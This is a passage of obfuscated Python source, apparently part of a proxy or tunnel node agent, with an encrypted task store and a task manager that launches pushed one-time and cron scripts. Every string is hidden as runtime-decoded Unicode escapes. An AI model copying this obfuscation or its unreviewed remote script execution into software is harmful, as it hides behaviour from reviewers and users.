        O0_var_1965 = {str(O0_var_1966): str(O0_var_1967) for O0_var_1966, O0_var_1967 in (O0_var_1962.get(codecs.decode('\\u0063\\u0072\\u006f\\u006e\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape')) or {}).items()}
        O0_var_1968 = []
        for O0_var_1969 in O0_var_1962.get(codecs.decode('\\u0068\\u0075\\u0062\\u0072\\u0065\\u0067\\u0073', 'unicode_escape')) or []:
            if isinstance(O0_var_1969, dict) and isinstance(O0_var_1969.get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')), str) and isinstance(O0_var_1969.get(codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')), str):
                O0_var_1970 = O0_var_1969.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'))
                O0_var_1968.append({codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): O0_var_1969[codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')], codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1969[codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')], codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): [int(O0_var_1971) for O0_var_1971 in O0_var_1970 if isinstance(O0_var_1971, (int, float)) and 1 <= int(O0_var_1971) <= 65535] if isinstance(O0_var_1970, list) else [], codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'): str(O0_var_1969.get(codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')) or codecs.decode('', 'unicode_escape')).strip().lower()})
        self.hubregs = O0_var_1968
        O0_var_1972 = O0_var_1962.get(codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'))
        if isinstance(O0_var_1972, dict):
            self.proxyports = {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): [int(O0_var_1973) for O0_var_1973 in O0_var_1972.get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')) or [] if isinstance(O0_var_1973, (int, float)) and 1 <= int(O0_var_1973) <= 65535], codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): [int(O0_var_1974) for O0_var_1974 in O0_var_1972.get(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')) or [] if isinstance(O0_var_1974, (int, float)) and 1 <= int(O0_var_1974) <= 65535]}
        else:
            self.proxyports = {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): [], codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): [int(O0_var_1975) for O0_var_1975 in O0_var_1972 or [] if isinstance(O0_var_1975, (int, float)) and 1 <= int(O0_var_1975) <= 65535]}
        O0_var_1976 = []
        for O0_var_1969 in O0_var_1962.get(codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u0062\\u0069\\u006e\\u0064\\u0073', 'unicode_escape')) or []:
            if isinstance(O0_var_1969, dict) and isinstance(O0_var_1969.get(codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')), str) and O0_var_1969.get(codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')) and isinstance(O0_var_1969.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')), (int, float)) and (1 <= int(O0_var_1969.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'))) <= 65535):
                O0_var_1977 = {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): int(O0_var_1969[codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')]), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): O0_var_1969[codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')]}
                if isinstance(O0_var_1969.get(codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')), str) and O0_var_1969[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')]:
                    O0_var_1977[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')] = O0_var_1969[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')]
                O0_var_1976.append(O0_var_1977)
        self.argobinds = O0_var_1976
        self.last_saved_at = O0_var_1961.get(codecs.decode('\\u0073\\u0061\\u0076\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'))
        Logger.info(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\U0001f4be\\u0020\\u5df2\\u6062\\u590d\\u6301\\u4e45\\u5316\\u4efb\\u52a1\\u003a\\u0020\\u006f\\u006e\\u0065\\u0074\\u0069\\u006d\\u0065\\u003d', 'unicode_escape') + str(len(O0_var_1963)) + codecs.decode('\\u002c\\u0020\\u0063\\u0072\\u006f\\u006e\\u003d', 'unicode_escape') + str(len(O0_var_1965)) + codecs.decode('\\u002c\\u0020\\u0068\\u0075\\u0062\\u0072\\u0065\\u0067\\u003d', 'unicode_escape') + str(len(O0_var_1968)) + codecs.decode('\\u002c\\u0020\\u0070\\u0072\\u006f\\u0078\\u0079\\u0070\\u006f\\u0072\\u0074\\u0028\\u0068\\u0075\\u0062\\u0029\\u003d', 'unicode_escape') + str(len(self.proxyports['hub'])) + codecs.decode('\\u002c\\u0020\\u0070\\u0072\\u006f\\u0078\\u0079\\u0070\\u006f\\u0072\\u0074\\u0028\\u006c\\u006f\\u0063\\u0061\\u006c\\u0029\\u003d', 'unicode_escape') + str(len(self.proxyports['local'])) + codecs.decode('\\u002c\\u0020\\u0061\\u0072\\u0067\\u006f\\u0062\\u0069\\u006e\\u0064\\u003d', 'unicode_escape') + str(len(O0_var_1976)))
        return (O0_var_1963, O0_var_1965)

    def get_hubregs(self):
        return list(self.hubregs or [])

    def get_proxyports(self):
        return {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): list((self.proxyports or {}).get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')) or []), codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): list((self.proxyports or {}).get(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')) or [])}

    def get_argobinds(self):
        return [dict(O0_var_1978) for O0_var_1978 in self.argobinds or []]

    def save_argobinds(self, O0_var_1979) -> bool:
        if not self.enabled or self.locked:
            return False
        O0_var_1980 = []
        for O0_var_1981 in O0_var_1979 or []:
            if not isinstance(O0_var_1981, dict) or not O0_var_1981.get(codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')):
                continue
            if not isinstance(O0_var_1981.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')), (int, float)) or not 1 <= int(O0_var_1981[codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')]) <= 65535:
                continue
            O0_var_1982 = {codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape'): int(O0_var_1981[codecs.decode('\\u0070\\u006f\\u0072\\u0074', 'unicode_escape')]), codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): str(O0_var_1981[codecs.decode('\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')])}
            if isinstance(O0_var_1981.get(codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')), str) and O0_var_1981[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')]:
                O0_var_1982[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')] = str(O0_var_1981[codecs.decode('\\u006b\\u0065\\u0079', 'unicode_escape')])
            O0_var_1980.append(O0_var_1982)
        self.argobinds = O0_var_1980
        return self.save(Config.onetasks, Config.crontasks)

    def save_proxyports(self, ports) -> bool:
        if not self.enabled or self.locked:
            return False

        def _clean(O0_var_1983):
            return sorted({int(O0_var_1984) for O0_var_1984 in O0_var_1983 or [] if isinstance(O0_var_1984, (int, float)) and 1 <= int(O0_var_1984) <= 65535})
        if isinstance(ports, dict):
            O0_var_1985 = {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): _clean(ports.get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'))), codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): _clean(ports.get(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')))}
        else:
            O0_var_1985 = {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): [], codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): _clean(ports)}
        self.proxyports = O0_var_1985
        return self.save(Config.onetasks, Config.crontasks)

    def save_hubregs(self, O0_var_1986) -> bool:
        if not self.enabled or self.locked:
            return False
        self.hubregs = [{codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): str(O0_var_1987[codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')]), codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'): str(O0_var_1987[codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape')]), codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): [int(O0_var_1988) for O0_var_1988 in O0_var_1987.get(codecs.decode('\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape')) or [] if isinstance(O0_var_1988, int) and 1 <= O0_var_1988 <= 65535], codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape'): str(O0_var_1987.get(codecs.decode('\\u0067\\u0072\\u006f\\u0075\\u0070', 'unicode_escape')) or codecs.decode('', 'unicode_escape')).strip().lower()} for O0_var_1987 in O0_var_1986 or [] if isinstance(O0_var_1987, dict) and O0_var_1987.get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')) and O0_var_1987.get(codecs.decode('\\u006b\\u006e\\u0061\\u006d\\u0065', 'unicode_escape'))]
        return self.save(Config.onetasks, Config.crontasks)

    def _quarantine(self, reason: str):
        try:
            if self.path and os.path.isfile(self.path):
                O0_var_1989 = str(self.path) + codecs.decode('\\u002e\\u0062\\u0061\\u0064\\u002d', 'unicode_escape') + str(time.time_ns())
                os.replace(self.path, O0_var_1989)
                Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020', 'unicode_escape') + str(reason) + codecs.decode('\\u002c\\u0020\\u539f\\u6587\\u4ef6\\u5df2\\u9694\\u79bb\\u003a\\u0020', 'unicode_escape') + str(O0_var_1989))
            else:
                Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020', 'unicode_escape') + str(reason))
        except OSError as exc:
            Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020', 'unicode_escape') + str(reason) + codecs.decode('\\u002c\\u0020\\u4e14\\u9694\\u79bb\\u5931\\u8d25\\u003a\\u0020', 'unicode_escape') + str(exc))

    def save(self, O0_var_1990, O0_var_1991) -> bool:
        if not self.enabled or self.locked:
            return False
        O0_var_1992 = None
        with self._lock:
            try:
                O0_var_1993 = {codecs.decode('\\u006d\\u0061\\u0067\\u0069\\u0063', 'unicode_escape'): self.MAGIC, codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): self.VERSION, codecs.decode('\\u0073\\u0061\\u0076\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape'): datetime.utcnow().strftime(codecs.decode('\\u0025\\u0059\\u002d\\u0025\\u006d\\u002d\\u0025\\u0064\\u0054\\u0025\\u0048\\u003a\\u0025\\u004d\\u003a\\u0025\\u0053\\u005a', 'unicode_escape')), codecs.decode('\\u0064\\u0061\\u0074\\u0061', 'unicode_escape'): {codecs.decode('\\u006f\\u006e\\u0065\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'): list(O0_var_1990 or []), codecs.decode('\\u0063\\u0072\\u006f\\u006e\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'): dict(O0_var_1991 or {}), codecs.decode('\\u0068\\u0075\\u0062\\u0072\\u0065\\u0067\\u0073', 'unicode_escape'): list(self.hubregs or []), codecs.decode('\\u0061\\u0072\\u0067\\u006f\\u0062\\u0069\\u006e\\u0064\\u0073', 'unicode_escape'): list(self.argobinds or []), codecs.decode('\\u0070\\u0072\\u006f\\u0078\\u0079\\u0070\\u006f\\u0072\\u0074\\u0073', 'unicode_escape'): {codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape'): list((self.proxyports or {}).get(codecs.decode('\\u0068\\u0075\\u0062', 'unicode_escape')) or []), codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'): list((self.proxyports or {}).get(codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')) or [])}}}
                O0_var_1994 = json.dumps(O0_var_1993, ensure_ascii=False).encode(codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape'))
                O0_var_1995 = CryptoManager.encrypt_data(O0_var_1994, self.key)
                O0_var_1996 = os.path.dirname(os.path.abspath(self.path))
                if O0_var_1996:
                    os.makedirs(O0_var_1996, exist_ok=True)
                O0_var_1992 = str(self.path) + codecs.decode('\\u002e\\u0074\\u006d\\u0070\\u002d', 'unicode_escape') + str(os.getpid())
                with open(O0_var_1992, codecs.decode('\\u0077', 'unicode_escape'), encoding=codecs.decode('\\u0075\\u0074\\u0066\\u002d\\u0038', 'unicode_escape')) as O0_var_1997:
                    O0_var_1997.write(O0_var_1995)
                    O0_var_1997.flush()
                    os.fsync(O0_var_1997.fileno())
                os.replace(O0_var_1992, self.path)
                self.last_saved_at = O0_var_1993[codecs.decode('\\u0073\\u0061\\u0076\\u0065\\u0064\\u005f\\u0061\\u0074', 'unicode_escape')]
                return True
            except Exception as exc:
                Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020\\u4fdd\\u5b58\\u5931\\u8d25\\u0020\\u0028\\u5185\\u5b58\\u4efb\\u52a1\\u4e0d\\u53d7\\u5f71\\u54cd\\u0029\\u003a\\u0020', 'unicode_escape') + str(exc))
                try:
                    if O0_var_1992 and os.path.isfile(O0_var_1992):
                        os.remove(O0_var_1992)
                except Exception:
                    pass
                return False

class TaskManager:
    codecs.decode('\\u000a\\u0020\\u0020\\u0020\\u0020\\u4efb\\u52a1\\u7ba1\\u7406\\u5668\\u0020\\u002d\\u0020\\u5185\\u5b58\\u5b58\\u50a8\\u0020\\u002b\\u0020\\u52a0\\u5bc6\\u6301\\u4e45\\u5316\\u0020\\u0028\\u0030\\u002e\\u0035\\u002e\\u0037\\u002c\\u0020\\u0064\\u006f\\u0063\\u0073\\u002f\\u0041\\u0050\\u0049\\u002e\\u004d\\u0044\\u0020\\u0037\\u002e\\u0031\\u0029\\u002c\\u0020\\u52a8\\u6001\\u6267\\u884c\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u542f\\u52a8\\u4efb\\u52a1\\u003a\\u0020\\u65b0\\u8868\\u51fa\\u73b0\\u65e7\\u8868\\u6ca1\\u6709\\u7684\\u4efb\\u52a1\\u8eab\\u4efd\\u65f6\\u6267\\u884c\\u6574\\u5f20\\u65b0\\u8868\\u003b\\u0020\\u6267\\u884c\\u4e32\\u884c\\u5316\\u000a\\u0020\\u0020\\u0020\\u0020\\u002d\\u0020\\u5b9a\\u65f6\\u4efb\\u52a1\\u003a\\u0020\\u0043\\u0072\\u006f\\u006e\\u0074\\u0061\\u0062\\u0020\\u8868\\u8fbe\\u5f0f\\u8c03\\u5ea6\\uff0c\\u540e\\u53f0\\u5faa\\u73af\\u68c0\\u67e5\\u000a\\u0020\\u0020\\u0020\\u0020', 'unicode_escape')

    def __init__(self, timeout: int=300, check_interval: int=30, O0_var_1998: int=None):
        self.timeout = timeout
        self.check_interval = check_interval
        self.max_log_size = O0_var_1998 or Config.MAX_TASK_LOG_SIZE
        Config.onetimetasks_log = deque(Config.onetimetasks_log, maxlen=self.max_log_size)
        Config.crontasks_log = deque(Config.crontasks_log, maxlen=self.max_log_size)
        self._cron_task: Optional[asyncio.Task] = None
        self._running = False
        self._executed_crons: set = set()
        self._onetime_lock = threading.Lock()
        self._onetime_launching = False
        self.store = TaskStore()
        try:
            O0_var_1999, O0_var_2000 = self.store.load()
        except Exception as exc:
            Logger.error(codecs.decode('\\u005b\\u0054\\u0061\\u0073\\u006b\\u0053\\u0074\\u006f\\u0072\\u0065\\u005d\\u0020\\u274c\\u0020\\u6062\\u590d\\u5f02\\u5e38\\u0020\\u0028\\u4ee5\\u7a7a\\u4efb\\u52a1\\u542f\\u52a8\\u0029\\u003a\\u0020', 'unicode_escape') + str(exc))
            O0_var_1999, O0_var_2000 = ([], {})
        if O0_var_1999:
            Config.onetasks = O0_var_1999
        if O0_var_2000:
            Config.crontasks = O0_var_2000
    TASK_META_LINE_RE = re.compile(codecs.decode('\\u005e\\u005c\\u0073\\u002a\\u0028\\u003f\\u003a\\u0023\\u007c\\u0072\\u0065\\u006d\\u005c\\u0062\\u0029\\u005c\\u0073\\u002a\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0074\\u0061\\u0073\\u006b\\u003a\\u005c\\u0073\\u002a\\u0028\\u002e\\u002a\\u0029\\u0024', 'unicode_escape'), re.IGNORECASE)

    @staticmethod
    def _parse_task_meta(script: str):
        for O0_var_2001 in str(script or codecs.decode('', 'unicode_escape')).split(codecs.decode('\\u000a', 'unicode_escape'))[:3]:
            O0_var_2002 = TaskManager.TASK_META_LINE_RE.match(O0_var_2001)
            if not O0_var_2002:
                continue
            O0_var_2003 = re.search(codecs.decode('\\u005c\\u0062\\u0069\\u0064\\u003d\\u0028\\u005c\\u0064\\u002b\\u0029\\u005c\\u0062', 'unicode_escape'), O0_var_2002.group(1))
            if not O0_var_2003:
                return None
            O0_var_2004 = re.search(codecs.decode('\\u005c\\u0062\\u0075\\u0070\\u0064\\u0061\\u0074\\u0065\\u0064\\u003d\\u0028\\u005c\\u0064\\u002b\\u0029\\u005c\\u0062', 'unicode_escape'), O0_var_2002.group(1))
            return (O0_var_2003.group(1), int(O0_var_2004.group(1)) if O0_var_2004 else 0)
        return None

    @staticmethod
    def _strip_task_meta(script: str) -> str:
        O0_var_2005 = str(script or codecs.decode('', 'unicode_escape')).split(codecs.decode('\\u000a', 'unicode_escape'))
        for O0_var_2006, O0_var_2007 in enumerate(O0_var_2005[:3]):
            if TaskManager.TASK_META_LINE_RE.match(O0_var_2007):
                return codecs.decode('\\u000a', 'unicode_escape').join(O0_var_2005[:O0_var_2006] + O0_var_2005[O0_var_2006 + 1:])
        return str(script or codecs.decode('', 'unicode_escape'))

    @staticmethod
    def _with_task_meta(script: str, task_id: str, updated: int) -> str:
        O0_var_2008 = TaskManager._strip_task_meta(script)
        O0_var_2009 = codecs.decode('\\u0072\\u0065\\u006d', 'unicode_escape') if os.name == codecs.decode('\\u006e\\u0074', 'unicode_escape') else codecs.decode('\\u0023', 'unicode_escape')
        O0_var_2010 = str(O0_var_2009) + codecs.decode('\\u0020\\u006b\\u0069\\u0073\\u0061\\u006d\\u0061\\u002d\\u0074\\u0061\\u0073\\u006b\\u003a\\u0020\\u0069\\u0064\\u003d', 'unicode_escape') + str(task_id) + codecs.decode('\\u0020\\u0075\\u0070\\u0064\\u0061\\u0074\\u0065\\u0064\\u003d', 'unicode_escape') + str(updated)
        O0_var_2011 = O0_var_2008.split(codecs.decode('\\u000a', 'unicode_escape'))
        O0_var_2012 = 1 if O0_var_2011 and O0_var_2011[0].startswith(codecs.decode('\\u0023\\u0021', 'unicode_escape')) else 0
        O0_var_2011.insert(O0_var_2012, O0_var_2010)
        return codecs.decode('\\u000a', 'unicode_escape').join(O0_var_2011)

    @classmethod
    def _normalize_onetime_tasks(cls, incoming: List[str], stored: List[str]) -> List[str]:
        O0_var_2013 = int(time.time() * 1000)
        O0_var_2014 = [{codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'): O0_var_2015, codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape'): cls._parse_task_meta(O0_var_2015), codecs.decode('\\u0065\\u0066\\u0066', 'unicode_escape'): cls._strip_task_meta(O0_var_2015).strip()} for O0_var_2015 in stored or []]
        O0_var_2016 = set()
        O0_var_2017: List[str] = []
        for O0_var_2018 in incoming or []:
            O0_var_2018 = str(O0_var_2018 or codecs.decode('', 'unicode_escape'))
            O0_var_2019 = cls._parse_task_meta(O0_var_2018)
            O0_var_2020 = cls._strip_task_meta(O0_var_2018).strip()
            O0_var_2021 = -1
            if O0_var_2019:
                for O0_var_2022, O0_var_2023 in enumerate(O0_var_2014):
                    if O0_var_2022 not in O0_var_2016 and O0_var_2023[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')] and (O0_var_2023[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][0] == O0_var_2019[0]):
                        O0_var_2021 = O0_var_2022
                        break
            if O0_var_2021 < 0:
                for O0_var_2022, O0_var_2023 in enumerate(O0_var_2014):
                    if O0_var_2022 not in O0_var_2016 and O0_var_2023[codecs.decode('\\u0065\\u0066\\u0066', 'unicode_escape')] == O0_var_2020 and (not O0_var_2019 or not O0_var_2023[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')]):
                        O0_var_2021 = O0_var_2022
                        break
            if O0_var_2021 < 0:
                O0_var_2017.append(cls._with_task_meta(O0_var_2020, str(O0_var_2013), O0_var_2013))
                continue
            O0_var_2023 = O0_var_2014[O0_var_2021]
            O0_var_2016.add(O0_var_2021)
            if O0_var_2023[codecs.decode('\\u0065\\u0066\\u0066', 'unicode_escape')] == O0_var_2020:
                O0_var_2024 = O0_var_2023[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')]
                if O0_var_2024:
                    O0_var_2017.append(cls._with_task_meta(O0_var_2023[codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape')], O0_var_2024[0], O0_var_2024[1]))
                else:
                    O0_var_2017.append(cls._with_task_meta(O0_var_2023[codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape')], O0_var_2019[0] if O0_var_2019 else str(O0_var_2013), O0_var_2019[1] if O0_var_2019 and O0_var_2019[1] else O0_var_2013))
                continue
            O0_var_2025 = O0_var_2023[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][0] if O0_var_2023[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')] else O0_var_2019[0] if O0_var_2019 else str(O0_var_2013)
            O0_var_2017.append(cls._with_task_meta(O0_var_2020, O0_var_2025, O0_var_2013))
        return O0_var_2017

    @classmethod
    def _normalize_cron_tasks(cls, incoming: Dict[str, str], stored: Dict[str, str]) -> Dict[str, str]:
        O0_var_2026 = int(time.time() * 1000)
        O0_var_2027 = [{codecs.decode('\\u0065\\u0078\\u0070\\u0072', 'unicode_escape'): O0_var_2028, codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape'): O0_var_2029, codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape'): cls._parse_task_meta(O0_var_2029), codecs.decode('\\u0065\\u0066\\u0066', 'unicode_escape'): cls._strip_task_meta(O0_var_2029).strip()} for O0_var_2028, O0_var_2029 in (stored or {}).items()]
        O0_var_2030 = set()
        O0_var_2031: Dict[str, str] = {}
        for O0_var_2032, O0_var_2033 in (incoming or {}).items():
            O0_var_2032 = str(O0_var_2032)
            O0_var_2033 = str(O0_var_2033 or codecs.decode('', 'unicode_escape'))
            O0_var_2034 = cls._parse_task_meta(O0_var_2033)
            O0_var_2035 = cls._strip_task_meta(O0_var_2033).strip()
            O0_var_2036 = -1
            if O0_var_2034:
                for O0_var_2037, O0_var_2038 in enumerate(O0_var_2027):
                    if O0_var_2037 not in O0_var_2030 and O0_var_2038[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')] and (O0_var_2038[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][0] == O0_var_2034[0]):
                        O0_var_2036 = O0_var_2037
                        break
            if O0_var_2036 < 0:
                for O0_var_2037, O0_var_2038 in enumerate(O0_var_2027):
                    if O0_var_2037 not in O0_var_2030 and O0_var_2038[codecs.decode('\\u0065\\u0078\\u0070\\u0072', 'unicode_escape')] == O0_var_2032 and (O0_var_2038[codecs.decode('\\u0065\\u0066\\u0066', 'unicode_escape')] == O0_var_2035) and (not O0_var_2034 or not O0_var_2038[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')]):
                        O0_var_2036 = O0_var_2037
                        break
            if O0_var_2036 < 0:
                O0_var_2031[O0_var_2032] = cls._with_task_meta(O0_var_2035, str(O0_var_2026), O0_var_2026)
                continue
            O0_var_2038 = O0_var_2027[O0_var_2036]
            O0_var_2030.add(O0_var_2036)
            if O0_var_2038[codecs.decode('\\u0065\\u0066\\u0066', 'unicode_escape')] == O0_var_2035 and O0_var_2038[codecs.decode('\\u0065\\u0078\\u0070\\u0072', 'unicode_escape')] == O0_var_2032:
                O0_var_2039 = O0_var_2038[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')]
                if O0_var_2039:
                    O0_var_2031[O0_var_2032] = cls._with_task_meta(O0_var_2038[codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape')], O0_var_2039[0], O0_var_2039[1])
                else:
                    O0_var_2031[O0_var_2032] = cls._with_task_meta(O0_var_2038[codecs.decode('\\u0072\\u0061\\u0077', 'unicode_escape')], O0_var_2034[0] if O0_var_2034 else str(O0_var_2026), O0_var_2034[1] if O0_var_2034 and O0_var_2034[1] else O0_var_2026)
                continue
            O0_var_2040 = O0_var_2038[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][0] if O0_var_2038[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')] else O0_var_2034[0] if O0_var_2034 else str(O0_var_2026)
            O0_var_2031[O0_var_2032] = cls._with_task_meta(O0_var_2035, O0_var_2040, O0_var_2026)
        return O0_var_2031

    @classmethod
    def _onetime_task_key(cls, script: str) -> tuple:
        O0_var_2041 = cls._parse_task_meta(script)
        return (O0_var_2041[0] if O0_var_2041 else codecs.decode('', 'unicode_escape'), cls._strip_task_meta(script).strip())

    @classmethod
    def _onetime_needs_launch(cls, old_tasks: List[str], new_tasks: List[str]) -> bool:
        O0_var_2042: Dict[tuple, int] = {}
        for O0_var_2043 in old_tasks or []:
            O0_var_2044 = cls._onetime_task_key(O0_var_2043)
            O0_var_2042[O0_var_2044] = O0_var_2042.get(O0_var_2044, 0) + 1
        for O0_var_2043 in new_tasks or []:
            O0_var_2044 = cls._onetime_task_key(O0_var_2043)
            if O0_var_2042.get(O0_var_2044, 0) <= 0:
                return True
            O0_var_2042[O0_var_2044] -= 1
        return False

    def set_onetime_tasks(self, O0_var_2045: List[str]) -> dict:
        with self._onetime_lock:
            O0_var_2046 = list(Config.onetasks or [])
            O0_var_2047 = self._normalize_onetime_tasks(O0_var_2045, O0_var_2046) if O0_var_2045 else []
            O0_var_2048 = bool(O0_var_2047) and self._onetime_needs_launch(O0_var_2046, O0_var_2047)
            Config.onetasks = O0_var_2047
            O0_var_2049 = self.store.save(Config.onetasks, Config.crontasks)
            O0_var_2050 = self._execute_onetime_list(list(O0_var_2047)) if O0_var_2048 else []
            return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'): len(O0_var_2047), codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'): list(O0_var_2047), codecs.decode('\\u0065\\u0078\\u0065\\u0063\\u0075\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_2050, codecs.decode('\\u0070\\u0065\\u0072\\u0073\\u0069\\u0073\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_2049}

    def get_onetime_tasks(self) -> dict:
        return {codecs.decode('\\u0073\\u0074\\u0061\\u0074\\u0075\\u0073', 'unicode_escape'): codecs.decode('\\u006f\\u006b', 'unicode_escape'), codecs.decode('\\u0063\\u006f\\u0075\\u006e\\u0074', 'unicode_escape'): len(Config.onetasks), codecs.decode('\\u0074\\u0061\\u0073\\u006b\\u0073', 'unicode_escape'): Config.onetasks}

    def _execute_onetime_list(self, O0_var_2051: List[str]) -> List[dict]:
        O0_var_2052 = []
        self._onetime_launching = True
        try:
            for O0_var_2053, O0_var_2054 in enumerate(list(O0_var_2051 or [])):
                try:
                    if Config.DEBUG:
                        Logger.debug(codecs.decode('\\U0001f680\\u0020\\u005b\\u004f\\u006e\\u0065\\u0054\\u0069\\u006d\\u0065\\u002d', 'unicode_escape') + str(O0_var_2053 + 1) + codecs.decode('\\u005d\\u0020\\u0045\\u0078\\u0065\\u0063\\u0075\\u0074\\u0069\\u006e\\u0067\\u003a\\u0020', 'unicode_escape') + str(O0_var_2054[:100]) + codecs.decode('\\u002e\\u002e\\u002e', 'unicode_escape'))
